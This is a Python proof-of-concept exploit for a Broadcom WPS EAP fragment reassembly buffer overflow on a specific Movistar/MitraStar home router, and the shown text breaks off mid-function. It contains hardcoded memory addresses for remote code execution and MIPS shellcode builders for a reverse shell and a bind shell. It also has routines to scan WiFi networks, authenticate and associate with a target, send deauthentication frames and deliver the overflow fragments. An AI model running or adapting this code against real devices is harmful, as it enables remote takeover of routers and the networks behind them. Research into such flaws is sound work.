#!/usr/bin/env python3
"""
WPSplinter PoC - Broadcom WPS EAP Fragment Reassembly Buffer Overflow
Target: MitraStar GPT-2541GNAC (Movistar HGU)
Based on: Quentin Kaiser's WPSplinter research (broadcom-wps)
"""

import argparse
import struct
import sys
import time
import os

try:
    from scapy.all import (
        RadioTap, Dot11, Dot11Auth, Dot11AssoReq, Dot11AssoResp,
        Dot11ProbeReq, Dot11ProbeResp, Dot11Elt, Dot11Deauth,
        LLC, SNAP, Raw, sendp, sniff, conf, AsyncSniffer,
        Dot11Beacon, EAPOL, EAP,
    )
    try:
        from scapy.all import Dot11FCS
    except ImportError:
        Dot11FCS = None
    HAS_SCAPY = True
except ImportError:
    HAS_SCAPY = False
    Dot11FCS = None
    print("[!] scapy not available - generating offline PCAP only")


def get_dot11(pkt):
    """Get the Dot11 layer, whether it's Dot11 or Dot11FCS."""
    if pkt.haslayer(Dot11):
        return pkt[Dot11]
    if Dot11FCS and pkt.haslayer(Dot11FCS):
        return pkt[Dot11FCS]
    return None


# ============================================================
# Constants
# ============================================================
EAP_CODE_REQUEST = 1
EAP_CODE_RESPONSE = 2
EAP_TYPE_IDENTITY = 1
EAP_TYPE_EXPANDED = 254
WFA_VENDOR_ID = b"\x00\x37\x2A"
WFA_VENDOR_TYPE = struct.pack(">I", 1)  # SimpleConfig
WSC_Start = 0x01
WSC_MSG = 0x04
WSC_FRAG_ACK = 0x06
WPS_FLAG_MF = 0x01
WPS_FLAG_LF = 0x02
WPS_ATTR_VERSION = 0x104A
WPS_ATTR_MSG_TYPE = 0x1022
WPS_ATTR_UUID_E = 0x1047
WPS_ATTR_MAC_ADDR = 0x1020
WPS_ATTR_ENROLLEE_NONCE = 0x101A
WPS_ATTR_PUBLIC_KEY = 0x1032
REASSEMBLY_BUF_OFFSET = 0x0814
DECLARED_LEN_OFFSET = 0x1014
TOTAL_LEN_OFFSET = 0x1018
BUFFER_SIZE = DECLARED_LEN_OFFSET - REASSEMBLY_BUF_OFFSET  # 2048

# RCE addresses (no ASLR, confirmed via disassembly + crash analysis)
# STA struct = 0x437C00 (derived: 4th arg to wps_processMsg = STA+0x32 = 0x437C32)
# Buffer = STA + 0x0814 = 0x438414 (confirmed: 2nd arg = buffer+14 = 0x438422)
# Payload data starts at buffer+14 = 0x438422 (14-byte WPS header prepended)
# All struct addresses must be 4-byte aligned for MIPS lw instructions.
# Since 0x438422 % 4 = 2, payload offsets must be 2 mod 4 for aligned addresses.
RCE_STA_ADDR      = 0x00437C00   # STA struct base
RCE_BUF_ADDR      = 0x00438414   # STA + 0x0814 (reassembly buffer start)
RCE_DATA_ADDR     = 0x00438422   # buffer + 14 (where payload[0] lands)
RCE_SC_ADDR       = 0x00438424   # Shellcode at payload[2] (4-byte aligned)
RCE_FAKE_STRUCT   = 0x00438524   # Fake struct at payload[0x102] (4-byte aligned)
RCE_FAKE_LEVEL2   = 0x00438624   # Level2 fake struct at payload[0x202] (aligned)
RCE_OVERFLOW_A0   = 34           # frag2 overflow offset for STA+0x1044 ($a0 source)
RCE_OVERFLOW_FUNC = 38           # frag2 overflow offset for STA+0x1048 (ap_eap_sm func ptr)
RCE_OVERFLOW_TICK = 42           # frag2 overflow offset for STA+0x104c (tick handler func ptr)

SHELLCODE_CREATEFILE = bytes.fromhex(
    "27bdffc0"  # addiu $sp, $sp, -64
    "3c082f74"  # lui $t0, 0x2f74   "/t"
    "35086d70"  # ori $t0, 0x6d70   "mp"
    "afa80000"  # sw $t0, 0($sp)
    "3c082f77"  # lui $t0, 0x2f77   "/w"
    "35087073"  # ori $t0, 0x7073   "ps"
    "afa80004"  # sw $t0, 4($sp)
    "3c087077"  # lui $t0, 0x7077   "pw"
    "35086e00"  # ori $t0, 0x6e00   "n\0"
    "afa80008"  # sw $t0, 8($sp)
    "03a02025"  # move $a0, $sp     → "/tmp/wpspwn"
    "3c050000"  # lui $a1, 0
    "34a50301"  # ori $a1, 0x0301   O_WRONLY|O_CREAT|O_TRUNC (MIPS)
    "3c060000"  # lui $a2, 0
    "34c601a4"  # ori $a2, 0x01a4   0644
    "3c020000"  # lui $v0, 0
    "34420fa5"  # ori $v0, 4005     __NR_open
    "0000000c"  # syscall
    "00408025"  # move $s0, $v0     save fd
    "3c085243"  # lui $t0, 0x5243   "RC"
    "35084520"  # ori $t0, 0x4520   "E "
    "afa80010"  # sw $t0, 16($sp)
    "3c085750"  # lui $t0, 0x5750   "WP"
    "35085370"  # ori $t0, 0x5370   "Sp"
    "afa80014"  # sw $t0, 20($sp)
    "3c086c69"  # lui $t0, 0x6c69   "li"
    "35086e74"  # ori $t0, 0x6e74   "nt"
    "afa80018"  # sw $t0, 24($sp)
    "3c086572"  # lui $t0, 0x6572   "er"
    "35080a00"  # ori $t0, 0x0a00   "\n\0"
    "afa8001c"  # sw $t0, 28($sp)
    "02002025"  # move $a0, $s0
    "27a50010"  # addiu $a1, $sp, 16
    "3c060000"  # lui $a2, 0
    "34c60011"  # ori $a2, 17       len
    "3c020000"  # lui $v0, 0
    "34420fa4"  # ori $v0, 4004     __NR_write
    "0000000c"  # syscall
    "02002025"  # move $a0, $s0
    "3c020000"  # lui $v0, 0
    "34420fa6"  # ori $v0, 4006     __NR_close
    "0000000c"  # syscall
    "00002025"  # move $a0, $zero
    "3c020000"  # lui $v0, 0
    "34420fa1"  # ori $v0, 4001     __NR_exit
    "0000000c"  # syscall
)


def build_revshell_shellcode(ip_str, port):
    """Build MIPS32 Big Endian reverse shell shellcode with fork().
    fork() first: parent exits cleanly, child does the reverse shell.
    Child doesn't inherit pending alarms from wps_monitor.
    socket() → connect(ip:port) → fork() → dup2(0,1,2) → execve("/bin/sh")
    Syscalls: socket=4183, connect=4170, fork=4002,
              dup2=4063, execve=4011, exit=4001"""
    parts = [int(x) for x in ip_str.split('.')]
    ip_hi = (parts[0] << 8) | parts[1]
    ip_lo = (parts[2] << 8) | parts[3]
    P = lambda x: struct.pack(">I", x)
    sc = b""
    sc += P(0x27BDFFC0)  # addiu $sp, $sp, -64
    # socket(AF_INET=2, SOCK_STREAM=2, 0) → fd in $v0
    sc += P(0x24040002)  # addiu $a0, $zero, 2
    sc += P(0x24050002)  # addiu $a1, $zero, 2
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24021057)  # addiu $v0, $zero, 4183
    sc += P(0x0000000C)  # syscall
    sc += P(0x00408025)  # move  $s0, $v0 (save fd)
    # sockaddr_in {AF_INET, port, ip} on stack
    sc += P(0x3C080002)  # lui  $t0, 0x0002
    sc += P(0x35080000 | (port & 0xFFFF))
    sc += P(0xAFA80000)  # sw   $t0, 0($sp)
    sc += P(0x3C080000 | (ip_hi & 0xFFFF))
    sc += P(0x35080000 | (ip_lo & 0xFFFF))
    sc += P(0xAFA80004)  # sw   $t0, 4($sp)
    sc += P(0xAFA00008)  # sw   $zero, 8($sp)
    sc += P(0xAFA0000C)  # sw   $zero, 12($sp)
    # connect(fd, &addr, 16)
    sc += P(0x02002025)  # move $a0, $s0
    sc += P(0x03A02825)  # move $a1, $sp
    sc += P(0x24060010)  # addiu $a2, $zero, 16
    sc += P(0x2402104A)  # addiu $v0, $zero, 4170
    sc += P(0x0000000C)  # syscall
    # fork() — child continues, parent exits
    sc += P(0x24020FA2)  # addiu $v0, $zero, 4002 (__NR_fork)
    sc += P(0x0000000C)  # syscall
    child_code_len = 17  # instructions from nop to end of execve
    sc += P(0x14400000 | (child_code_len & 0xFFFF))  # bne $v0, $zero, parent_exit
    sc += P(0x00000000)  # nop (delay slot)
    # === CHILD: dup2 → execve ===
    # dup2(fd, 0) dup2(fd, 1) dup2(fd, 2)
    for fd_num in (0, 1, 2):
        sc += P(0x02002025)  # move $a0, $s0
        sc += P(0x24050000 | fd_num)
        sc += P(0x24020FDF)  # addiu $v0, $zero, 4063
        sc += P(0x0000000C)  # syscall
    # execve("/bin/sh", ["/bin/sh", NULL], NULL)
    sc += P(0x3C082F62)  # lui  $t0, 0x2F62  "/b"
    sc += P(0x3508696E)  # ori  $t0, 0x696E  "in"
    sc += P(0xAFA80010)  # sw   $t0, 16($sp)
    sc += P(0x3C082F73)  # lui  $t0, 0x2F73  "/s"
    sc += P(0x35086800)  # ori  $t0, 0x6800  "h\0"
    sc += P(0xAFA80014)  # sw   $t0, 20($sp)
    sc += P(0x27A80010)  # addiu $t0, $sp, 16
    sc += P(0xAFA80018)  # sw   $t0, 24($sp) argv[0]
    sc += P(0xAFA0001C)  # sw   $zero, 28($sp) NULL
    sc += P(0x27A40010)  # addiu $a0, $sp, 16
    sc += P(0x27A50018)  # addiu $a1, $sp, 24
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24020FAB)  # addiu $v0, $zero, 4011
    sc += P(0x0000000C)  # syscall
    # === PARENT EXIT ===
    sc += P(0x00002025)  # move  $a0, $zero
    sc += P(0x24020FA1)  # addiu $v0, $zero, 4001 (__NR_exit)
    sc += P(0x0000000C)  # syscall
    return sc


def build_bindshell_shellcode(port):
    """Build MIPS32 Big Endian bind shell shellcode with fork().
    fork() first: parent exits cleanly, child does the bind shell.
    Child doesn't inherit pending alarms (timers) from wps_monitor.
    socket() → bind(port) → listen() → fork() → accept() → dup2(0,1,2) → execve("/bin/sh")
    Syscalls: socket=4183, bind=4169, listen=4174, fork=4002,
              accept=4168, dup2=4063, execve=4011, exit=4001"""
    P = lambda x: struct.pack(">I", x)
    sc = b""
    sc += P(0x27BDFFC0)  # addiu $sp, $sp, -64
    # socket(AF_INET=2, SOCK_STREAM=2, 0)
    sc += P(0x24040002)  # addiu $a0, $zero, 2
    sc += P(0x24050002)  # addiu $a1, $zero, 2
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24021057)  # addiu $v0, $zero, 4183
    sc += P(0x0000000C)  # syscall
    sc += P(0x00408025)  # move  $s0, $v0 (server fd)
    # sockaddr_in {AF_INET, port, 0.0.0.0}
    sc += P(0x3C080002)  # lui   $t0, 0x0002
    sc += P(0x35080000 | (port & 0xFFFF))  # ori $t0, port
    sc += P(0xAFA80000)  # sw    $t0, 0($sp)
    sc += P(0xAFA00004)  # sw    $zero, 4($sp) INADDR_ANY
    sc += P(0xAFA00008)  # sw    $zero, 8($sp)
    sc += P(0xAFA0000C)  # sw    $zero, 12($sp)
    # bind(fd, &addr, 16)
    sc += P(0x02002025)  # move  $a0, $s0
    sc += P(0x03A02825)  # move  $a1, $sp
    sc += P(0x24060010)  # addiu $a2, $zero, 16
    sc += P(0x24021049)  # addiu $v0, $zero, 4169
    sc += P(0x0000000C)  # syscall
    # listen(fd, 1)
    sc += P(0x02002025)  # move  $a0, $s0
    sc += P(0x24050001)  # addiu $a1, $zero, 1
    sc += P(0x2402104E)  # addiu $v0, $zero, 4174
    sc += P(0x0000000C)  # syscall
    # fork() — child=0 continues to accept, parent exits
    sc += P(0x24020FA2)  # addiu $v0, $zero, 4002 (__NR_fork)
    sc += P(0x0000000C)  # syscall
    # child: $v0=0, parent: $v0=child_pid (>0)
    child_code_len = 23  # instructions from nop to end of execve
    sc += P(0x14400000 | (child_code_len & 0xFFFF))  # bne $v0, $zero, parent_exit
    sc += P(0x00000000)  # nop (delay slot)
    # === CHILD: accept → dup2 → execve ===
    # accept(fd, NULL, NULL)
    sc += P(0x02002025)  # move  $a0, $s0
    sc += P(0x00002825)  # move  $a1, $zero
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24021048)  # addiu $v0, $zero, 4168
    sc += P(0x0000000C)  # syscall
    sc += P(0x00408825)  # move  $s1, $v0 (client fd)
    # dup2(client_fd, 0/1/2)
    for fd_num in (0, 1, 2):
        sc += P(0x02202025)  # move  $a0, $s1
        sc += P(0x24050000 | fd_num)  # addiu $a1, $zero, fd_num
        sc += P(0x24020FDF)  # addiu $v0, $zero, 4063
        sc += P(0x0000000C)  # syscall
    # execve("/bin/sh", ["/bin/sh", NULL], NULL)
    sc += P(0x3C082F62)  # lui   $t0, 0x2F62 "/b"
    sc += P(0x3508696E)  # ori   $t0, 0x696E "in"
    sc += P(0xAFA80010)  # sw    $t0, 16($sp)
    sc += P(0x3C082F73)  # lui   $t0, 0x2F73 "/s"
    sc += P(0x35086800)  # ori   $t0, 0x6800 "h\0"
    sc += P(0xAFA80014)  # sw    $t0, 20($sp)
    sc += P(0x27A80010)  # addiu $t0, $sp, 16
    sc += P(0xAFA80018)  # sw    $t0, 24($sp) argv[0]
    sc += P(0xAFA0001C)  # sw    $zero, 28($sp) NULL
    sc += P(0x27A40010)  # addiu $a0, $sp, 16
    sc += P(0x27A50018)  # addiu $a1, $sp, 24
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24020FAB)  # addiu $v0, $zero, 4011
    sc += P(0x0000000C)  # syscall
    # === PARENT EXIT ===
    sc += P(0x00002025)  # move  $a0, $zero
    sc += P(0x24020FA1)  # addiu $v0, $zero, 4001 (__NR_exit)
    sc += P(0x0000000C)  # syscall
    return sc



# ============================================================
# EAP-WSC Frame builders
# ============================================================

def build_wps_tlv(attr_type, value):
    return struct.pack(">HH", attr_type, len(value)) + value


def build_eap_wsc_fragment(identifier, opcode, flags, payload,
                           declared_length=None):
    wsc = WFA_VENDOR_ID + WFA_VENDOR_TYPE
    wsc += bytes([opcode, flags])
    if flags & WPS_FLAG_LF and declared_length is not None:
        wsc += struct.pack(">H", declared_length)
    wsc += payload
    eap_len = 5 + len(wsc)
    eap = struct.pack(">BBH", EAP_CODE_RESPONSE, identifier, eap_len)
    eap += bytes([EAP_TYPE_EXPANDED])
    eap += wsc
    return eap


def build_eapol_frame(eap_data):
    return struct.pack(">BBH", 1, 0, len(eap_data)) + eap_data


def build_802_11_data(src, dst, bssid, eapol_data):
    if not HAS_SCAPY:
        return None
    return RadioTap() / \
        Dot11(type=2, subtype=0, addr1=dst, addr2=src, addr3=bssid,
              FCfield="to_DS") / \
        LLC(dsap=0xaa, ssap=0xaa, ctrl=3) / \
        SNAP(OUI=0, code=0x888e) / \
        Raw(load=eapol_data)


def parse_eap_from_frame(pkt):
    """Extract EAP fields from a sniffed 802.11 data frame."""
    # Method 1: Scapy parsed EAPOL/EAP natively
    if pkt.haslayer(EAPOL):
        eapol = pkt[EAPOL]
        if eapol.type == 0 and pkt.haslayer(EAP):
            eap = pkt[EAP]
            eap_type = getattr(eap, 'type', None)
            wsc_opcode = None
            eap_raw = bytes(eap)
            if eap_type == EAP_TYPE_EXPANDED and len(eap_raw) >= 13:
                # EAP header(5) + VendorId(3) + VendorType(4) + OpCode(1)
                wsc_opcode = eap_raw[12]
            return {
                "code": eap.code, "id": eap.id, "length": eap.len,
                "type": eap_type, "wsc_opcode": wsc_opcode,
                "raw": eap_raw,
            }
    # Method 2: Fallback to Raw layer parsing
    if pkt.haslayer(Raw):
        raw = bytes(pkt[Raw])
        if len(raw) >= 4:
            eapol_ver, eapol_type, eapol_len = struct.unpack(">BBH", raw[:4])
            if eapol_type == 0 and len(raw) >= 4 + 4:
                eap_data = raw[4:]
                code, eid, elen = struct.unpack(">BBH", eap_data[:4])
                eap_type = eap_data[4] if len(eap_data) > 4 else None
                wsc_opcode = None
                if eap_type == EAP_TYPE_EXPANDED and len(eap_data) >= 13:
                    wsc_opcode = eap_data[12]
                return {
                    "code": code, "id": eid, "length": elen,
                    "type": eap_type, "wsc_opcode": wsc_opcode,
                    "raw": eap_data,
                }
    return None


# ============================================================
# WPSplinter Exploit
# ============================================================

class WPSplinterExploit:
    def __init__(self, interface, target_bssid=None, target_ssid=None,
                 channel=None, src_mac=None, mode="check", verbose=True,
                 shellcode=None):
        self.interface = interface
        self.target_bssid = target_bssid
        self.target_ssid = target_ssid
        self.channel = channel
        self.src_mac = src_mac or self._random_mac()
        self.mode = mode
        self.verbose = verbose
        self.shellcode = shellcode or SHELLCODE_CREATEFILE
        self.eap_id = 1
        self.pcap_frames = []

    def scan_for_target(self, ssid=None):
        """Scan channels 1-13 for target AP by BSSID or SSID.
        Returns (bssid, channel, essid) or (None, None, None)."""
        if not HAS_SCAPY:
            return None, None, None
        target_bssid = self.target_bssid.lower() if self.target_bssid else None
        result = {"bssid": None, "channel": None, "essid": None}

        def _beacon_handler(pkt):
            if result["channel"]:
                return
            if not pkt.haslayer(Dot11Beacon):
                return
            d = get_dot11(pkt)
            if d is None or not d.addr2:
                return
            bssid = d.addr2.lower()
            elt = pkt.getlayer(Dot11Elt)
            essid = None
            ch = None
            while elt:
                if elt.ID == 0:
                    essid = elt.info.decode(errors='ignore')
                if elt.ID == 3 and len(elt.info) >= 1:
                    ch = elt.info[0]
                elt = elt.payload.getlayer(Dot11Elt)
            if ch is None:
                return
            if target_bssid and bssid == target_bssid:
                result["bssid"] = bssid
                result["channel"] = ch
                result["essid"] = essid
            elif ssid and essid == ssid:
                result["bssid"] = bssid
                result["channel"] = ch
                result["essid"] = essid

        for dwell in (0.3, 1.0):
            for ch in range(1, 14):
                os.system(f"iw dev {self.interface} set channel {ch} 2>/dev/null")
                sniff(iface=self.interface, timeout=dwell,
                      lfilter=lambda p: p.haslayer(Dot11Beacon),
                      prn=_beacon_handler, store=0)
                if result["channel"]:
                    return result["bssid"], result["channel"], result["essid"]

        return None, None, None

    def scan_all_networks(self, scan_time=2):
        """Scan channels 1-13 and collect all APs with ESSID/crypto/WPS info."""
        if not HAS_SCAPY:
            return []
        aps = {}

        def _beacon_handler(pkt):
            if not pkt.haslayer(Dot11Beacon):
                return
            d = get_dot11(pkt)
            if d is None or not d.addr2:
                return
            bssid = d.addr2.upper()
            if bssid in aps:
                return
            essid = ""
            wps = False
            crypto = set()
            ch = None
            elt = pkt[Dot11Elt] if pkt.haslayer(Dot11Elt) else None
            while elt:
                if elt.ID == 0:
                    try:
                        essid = elt.info.decode("utf-8", errors="replace")
                    except Exception:
                        essid = elt.info.hex()
                elif elt.ID == 3 and elt.info:
                    ch = elt.info[0]
                elif elt.ID == 48:
                    crypto.add("WPA2")
                elif elt.ID == 221:
                    info = bytes(elt.info) if elt.info else b""
                    if info[:4] == b"\x00\x50\xf2\x01":
                        crypto.add("WPA")
                    if info[:4] == b"\x00\x50\xf2\x04":
                        wps = True
                elt = elt.payload if elt.payload and isinstance(elt.payload, Dot11Elt) else None
            aps[bssid] = {
                "essid": essid or "<hidden>",
                "bssid": bssid,
                "channel": ch or 0,
                "wps": wps,
                "crypto": "/".join(sorted(crypto)) or "Open",
            }

        print(f"[*] Scanning WiFi networks on {self.interface} ...")
        for ch in range(1, 14):
            os.system(f"iw dev {self.interface} set channel {ch} 2>/dev/null")
            sniff(iface=self.interface, timeout=scan_time,
                  prn=_beacon_handler, store=0)
            #sys.stdout.write(
            #    f"\r    Channel {ch}/13 - {len(aps)} APs found")
            #sys.stdout.flush()
        #print()
        return list(aps.values())

    def set_channel(self, channel):
        self.channel = channel
        os.system(f"iw dev {self.interface} set channel {channel}")

    def _send_deauth(self):
        if not HAS_SCAPY or not self.target_bssid:
            return
        deauth = RadioTap() / \
            Dot11(type=0, subtype=12, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid) / \
            Dot11Deauth(reason=3)
        for _ in range(3):
            sendp(deauth, iface=self.interface, verbose=0)
            time.sleep(0.05)

    def _random_mac(self):
        import random
        mac = [0x02, 0x00] + [random.randint(0, 255) for _ in range(4)]
        return ":".join(f"{b:02x}" for b in mac)

    def log(self, msg):
        if self.verbose:
            print(f"[*] {msg}")

    def _build_rce_frag1(self, size):
        """Build fragment 1 payload with shellcode and fake structs.
        Payload data lands at buffer+14 (address 0x438422).
        All target addresses must be 4-byte aligned for MIPS lw."""
        payload = bytearray(size)
        sc = self.shellcode
        if len(sc) > 0x100 - 2:
            self.log(f"WARNING: Shellcode {len(sc)}B truncated to {0x100-2}B")
            sc = sc[:0x100 - 2]
        payload[2:2+len(sc)] = sc

        struct.pack_into(">I", payload, 0x112, RCE_FAKE_LEVEL2)
        struct.pack_into(">I", payload, 0x106, 0x00000000)
        struct.pack_into(">I", payload, 0x3CA, 0x00000005)
        return bytes(payload)

    def _build_wsc_m1_payload(self, size):
        payload = b""
        payload += build_wps_tlv(WPS_ATTR_VERSION, b"\x20")
        payload += build_wps_tlv(WPS_ATTR_MSG_TYPE, b"\x04")  # M1
        payload += build_wps_tlv(WPS_ATTR_UUID_E, os.urandom(16))
        mac_bytes = bytes.fromhex(self.src_mac.replace(":", ""))
        payload += build_wps_tlv(WPS_ATTR_MAC_ADDR, mac_bytes)
        payload += build_wps_tlv(WPS_ATTR_ENROLLEE_NONCE, os.urandom(16))
        remaining = size - len(payload) - 4
        if remaining > 0:
            payload += build_wps_tlv(WPS_ATTR_PUBLIC_KEY, b"\x41" * remaining)
        return payload

    def build_overflow_fragments(self, start_eap_id=2):
        """Build RCE overflow fragments (2 fragments)."""
        fragments = []
        eap_id = start_eap_id

        frag1_payload = self._build_rce_frag1(1024)
        frag1 = build_eap_wsc_fragment(
            identifier=eap_id, opcode=WSC_MSG,
            flags=WPS_FLAG_MF | WPS_FLAG_LF,
            payload=frag1_payload, declared_length=0xFFFF,
        )
        fragments.append((frag1,
            f"Fragment 1: MF+LF, RCE payload (shellcode+fake structs), "
            f"{len(frag1_payload)} bytes"))

        frag2_size = 1450
        frag2_payload = bytearray(b"\x41" * frag2_size)
        struct.pack_into(">I", frag2_payload,
                         1024 + RCE_OVERFLOW_A0, RCE_FAKE_STRUCT)
        struct.pack_into(">I", frag2_payload,
                         1024 + RCE_OVERFLOW_FUNC, RCE_SC_ADDR)
        struct.pack_into(">I", frag2_payload,
                         1024 + RCE_OVERFLOW_TICK, RCE_SC_ADDR)
        control_offsets = {RCE_OVERFLOW_A0, RCE_OVERFLOW_FUNC,
                          RCE_OVERFLOW_TICK}
        for off in [0, 4, 8, 10, 14, 18, 22, 26, 30]:
            if 1024 + off + 4 <= frag2_size and off not in control_offsets:
                overlaps = False
                for ctrl in control_offsets:
                    if not (off + 4 <= ctrl or off >= ctrl + 4):
                        overlaps = True
                        break
                if not overlaps:
                    struct.pack_into(">I", frag2_payload,
                                    1024 + off, 0x00000000)
        frag2 = build_eap_wsc_fragment(
            identifier=eap_id, opcode=WSC_MSG,
            flags=0, payload=bytes(frag2_payload),
        )
        fragments.append((frag2,
            f"Fragment 2: LAST, RCE overflow, {frag2_size} bytes "
            f"($a0→0x{RCE_FAKE_STRUCT:08x}, func→0x{RCE_SC_ADDR:08x}, "
            f"tick→0x{RCE_SC_ADDR:08x})"))

        return fragments

    def _sniff_eap(self, timeout=5, expect_code=None, expect_wsc=None):
        """Sniff for an EAP frame from the AP directed at us."""
        my_mac = self.src_mac.lower()
        target = self.target_bssid.lower()

        def is_eap_for_us(pkt):
            d = get_dot11(pkt)
            if not d:
                return False
            if not d.addr1 or d.addr1.lower() != my_mac:
                return False
            if not d.addr2 or d.addr2.lower() != target:
                return False
            eap = parse_eap_from_frame(pkt)
            if not eap:
                return False
            if expect_code and eap["code"] != expect_code:
                return False
            if expect_wsc is not None and eap["wsc_opcode"] != expect_wsc:
                return False
            return True

        pkts = sniff(iface=self.interface, timeout=timeout,
                     lfilter=is_eap_for_us, count=1)
        if pkts:
            return parse_eap_from_frame(pkts[0])
        return None

    def _run_check(self, quiet=False):
        """Core WPS vulnerability check against self.target_bssid/channel.
        Returns: 'VULNERABLE', 'NOT_VULN', 'WPS_BUSY', or 'ERROR: <reason>'
        Shared by --mode check and --mode analyze."""
        if not HAS_SCAPY:
            return "NOT_VULN"
        conf.iface = self.interface
        my_mac = self.src_mac.lower()

        def _log(msg):
            if not quiet:
                self.log(msg)

        self.set_channel(self.channel)

        if not getattr(self, 'essid', None):
            probe = RadioTap() / Dot11(
                type=0, subtype=4, addr1=self.target_bssid,
                addr2=self.src_mac, addr3=self.target_bssid
            ) / Dot11ProbeReq() / Dot11Elt(ID=0, info=b"") / \
                Dot11Elt(ID=1, info=b"\x02\x04\x0b\x16")
            sendp(probe, iface=self.interface, verbose=0)
            probes = sniff(iface=self.interface, timeout=3,
                lfilter=lambda p: (get_dot11(p) is not None
                    and get_dot11(p).addr3 is not None
                    and get_dot11(p).addr3.lower() ==
                        self.target_bssid.lower()
                    and (p.haslayer(Dot11ProbeResp)
                         or p.haslayer(Dot11Beacon))),
                count=3, store=1)
            for pp in probes:
                elt = pp[Dot11Elt] if pp.haslayer(Dot11Elt) else None
                while elt:
                    if elt.ID == 0 and elt.info:
                        self.essid = elt.info.decode(errors='ignore')
                        break
                    elt = (elt.payload
                           if elt.payload
                              and isinstance(elt.payload, Dot11Elt)
                           else None)
                if getattr(self, 'essid', None):
                    break

        auth = RadioTap() / Dot11(
            type=0, subtype=11, addr1=self.target_bssid,
            addr2=self.src_mac, addr3=self.target_bssid
        ) / Dot11Auth(algo=0, seqnum=1, status=0)

        def _auth_filter(p):
            if not p.haslayer(Dot11Auth):
                return False
            d = get_dot11(p)
            return (d is not None and d.addr1
                    and d.addr1.lower() == my_mac
                    and d.addr2
                    and d.addr2.lower() == self.target_bssid.lower())

        sniffer = AsyncSniffer(iface=self.interface, timeout=5,
                               lfilter=_auth_filter)
        sniffer.start()
        time.sleep(0.1)
        for _ in range(5):
            sendp(auth, iface=self.interface, verbose=0)
            time.sleep(0.05)
        sniffer.join()
        if not sniffer.results:
            return "ERROR: No Auth"
        _log("Authentication OK")

        essid_bytes = getattr(self, 'essid', '') or ''
        if isinstance(essid_bytes, str):
            essid_bytes = essid_bytes.encode()
        wps_assoc_ie = (
            b"\x00\x50\xf2\x04" +
            build_wps_tlv(WPS_ATTR_VERSION, b"\x10") +
            build_wps_tlv(0x1008, struct.pack(">H", 0x008c)) +
            build_wps_tlv(0x100E, struct.pack(">H", 0x0000)) +
            build_wps_tlv(0x103C, b"\x01") +
            build_wps_tlv(0x1049,
                          b"\x00\x06\x00\x37\x2A\x00\x01\x20")
        )
        assoc = RadioTap() / Dot11(
            type=0, subtype=0, addr1=self.target_bssid,
            addr2=self.src_mac, addr3=self.target_bssid
        ) / Dot11AssoReq(cap=0x0431, listen_interval=3) / \
            Dot11Elt(ID=0, info=essid_bytes) / \
            Dot11Elt(ID=1,
                     info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
            Dot11Elt(ID=221, info=wps_assoc_ie)

        def _assoc_filter(p):
            if not p.haslayer(Dot11AssoResp):
                return False
            d = get_dot11(p)
            return (d is not None and d.addr1
                    and d.addr1.lower() == my_mac)

        sniffer2 = AsyncSniffer(iface=self.interface, timeout=5,
                                lfilter=_assoc_filter)
        sniffer2.start()
        time.sleep(0.1)
        for _ in range(5):
            sendp(assoc, iface=self.interface, verbose=0)
            time.sleep(0.05)
        sniffer2.join()
        if not sniffer2.results:
            return "ERROR: No Assoc"
        status = sniffer2.results[0][Dot11AssoResp].status
        if status != 0:
            return "ERROR: Assoc reject"
        _log("Association OK")

        time.sleep(0.3)

        eapol_start = RadioTap() / Dot11(
            type=2, subtype=0, addr1=self.target_bssid,
            addr2=self.src_mac, addr3=self.target_bssid,
            FCfield="to_DS"
        ) / LLC(dsap=0xaa, ssap=0xaa, ctrl=3) / \
            SNAP(OUI=0, code=0x888e) / \
            Raw(load=struct.pack(">BBH", 1, 1, 0))

        eap_req = None
        for attempt in range(5):
            sendp(eapol_start, iface=self.interface, verbose=0)
            eap_req = self._sniff_eap(timeout=3,
                                      expect_code=EAP_CODE_REQUEST)
            if eap_req:
                break
            time.sleep(0.5)

        if not eap_req:
            target_lower = self.target_bssid.lower()

            def _any_from_ap(p):
                d = get_dot11(p)
                if d is None:
                    return False
                return ((d.addr1 and d.addr1.lower() == my_mac) or
                        (d.addr2 and d.addr2.lower() == target_lower))

            sendp(eapol_start, iface=self.interface, verbose=0)
            debug_pkts = sniff(iface=self.interface, timeout=5,
                               lfilter=_any_from_ap)
            if debug_pkts:
                for dp in debug_pkts[:10]:
                    eap_check = parse_eap_from_frame(dp)
                    if (eap_check
                            and eap_check["code"] == EAP_CODE_REQUEST):
                        eap_req = eap_check
                        break

        if not eap_req:
            self._send_deauth()
            return "WPS_BUSY"
        _log("EAP Identity exchange started")

        identity_str = b"WFA-SimpleConfig-Enrollee-1-0"

        def _send_identity(eid):
            resp = struct.pack(">BBH", EAP_CODE_RESPONSE, eid,
                               5 + len(identity_str))
            resp += bytes([EAP_TYPE_IDENTITY]) + identity_str
            sendp(build_802_11_data(self.src_mac, self.target_bssid,
                self.target_bssid, build_eapol_frame(resp)),
                iface=self.interface, verbose=0)

        _send_identity(eap_req["id"])
        last_id = eap_req["id"]
        wsc_start = None
        deadline = time.time() + 10
        while time.time() < deadline:
            rem = max(0.1, deadline - time.time())
            eap = self._sniff_eap(timeout=min(2.0, rem),
                                  expect_code=EAP_CODE_REQUEST)
            if not eap:
                _send_identity(last_id)
                continue
            if eap.get("wsc_opcode") == WSC_Start:
                wsc_start = eap
                break
            if eap.get("type") == EAP_TYPE_IDENTITY:
                last_id = eap["id"]
                _send_identity(last_id)

        if not wsc_start:
            self._send_deauth()
            return "WPS_BUSY"
        _log("WSC session established")

        frag1_payload = self._build_wsc_m1_payload(1024)
        check_id = wsc_start["id"] + 1
        frag = build_eap_wsc_fragment(
            identifier=check_id, opcode=WSC_MSG,
            flags=WPS_FLAG_MF | WPS_FLAG_LF,
            payload=frag1_payload, declared_length=0xFFFF,
        )
        sendp(build_802_11_data(self.src_mac, self.target_bssid,
            self.target_bssid, build_eapol_frame(frag)),
            iface=self.interface, verbose=0)

        frag_ack = self._sniff_eap(timeout=5,
            expect_code=EAP_CODE_REQUEST, expect_wsc=WSC_FRAG_ACK)

        if frag_ack:
            last_frag = build_eap_wsc_fragment(
                identifier=frag_ack["id"],
                opcode=WSC_MSG, flags=0,
                payload=b"\x00" * 16,
            )
            sendp(build_802_11_data(self.src_mac, self.target_bssid,
